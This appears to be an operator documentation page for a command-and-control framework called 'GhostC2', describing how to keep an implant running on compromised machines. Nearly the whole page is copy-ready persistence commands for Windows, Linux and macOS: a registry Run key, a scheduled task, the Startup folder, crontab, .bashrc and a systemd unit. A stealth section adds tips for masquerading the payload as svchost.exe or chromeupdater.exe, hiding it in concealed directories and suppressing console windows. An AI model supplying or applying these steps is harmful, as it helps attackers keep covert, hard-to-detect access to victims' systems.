# 🧷 Persistence Techniques

Once a GhostC2 payload is executed on a target system, persistence ensures it continues to run across reboots or user logouts.

This page outlines manual and automated methods to maintain access after initial execution.

---

## 🪟 Windows Persistence

### 🔹 1. Registry Run Key (Current User)

Adds the payload to the user's startup programs.

```powershell
reg add "HKCU\Software\Microsoft\Windows\CurrentVersion\Run" /v ghostsvc /d "%APPDATA%\ghostsvc.exe"
```

Make sure your payload is dropped to:

```
%APPDATA%\ghostsvc.exe
```

---

### 🔹 2. Scheduled Task (Silent Background Start)

Creates a scheduled task that runs the payload silently at logon:

```powershell
schtasks /create /tn "GhostService" /tr "%APPDATA%\ghostsvc.exe" /sc onlogon /rl highest /f
```

---

### 🔹 3. Startup Folder (Basic Method)

Drop your payload or a `.lnk` shortcut to:

```
%APPDATA%\Microsoft\Windows\Start Menu\Programs\Startup
```

It will automatically execute on login. Note: This is visible in the Start Menu and easily found by users.

---

## 🐧 Linux/macOS Persistence

### 🔸 1. Crontab @reboot

Add a line to the user's crontab to run the agent on every reboot:

```bash
(crontab -l ; echo "@reboot /home/user/.ghostsvc") | crontab -
```

Ensure the payload is stored at `/home/user/.ghostsvc` and marked executable.

---

### 🔸 2. `.bashrc` or `.zshrc` Injection

Append execution to a shell startup script:

```bash
echo "/home/user/.ghostsvc &" >> ~/.bashrc
```

This works on login for terminal environments.

---

### 🔸 3. systemd Service (Advanced)

Create a persistent background service:

```bash
sudo nano /etc/systemd/system/ghostsvc.service
```

Paste:

```ini
[Unit]
Description=GhostC2 Agent

[Service]
ExecStart=/home/user/.ghostsvc
Restart=always

[Install]
WantedBy=multi-user.target
```

Then enable:

```bash
sudo systemctl enable ghostsvc
sudo systemctl start ghostsvc
```

---

## 🛡️ Tips for Stealth

- Rename payload to `svchost.exe`, `chromeupdater.exe`, or `RuntimeBroker.exe`
- Use hidden directories like:
  - `%APPDATA%\Microsoft\CLR`
  - `~/.local/.cache/.svc`
- Compile `.exe` with `--noconsole` to suppress pop-ups

---

## 🔥 Pairing with Stagers

You can:
- Use a stager to drop the payload
- Then use PowerShell to set up persistence
- Or bake persistence logic directly into the stager script

---

## ⏭ Next

- [Operator Console](./Operator-Usage)
- [Red Team Deployment](./Deployment-Tips)
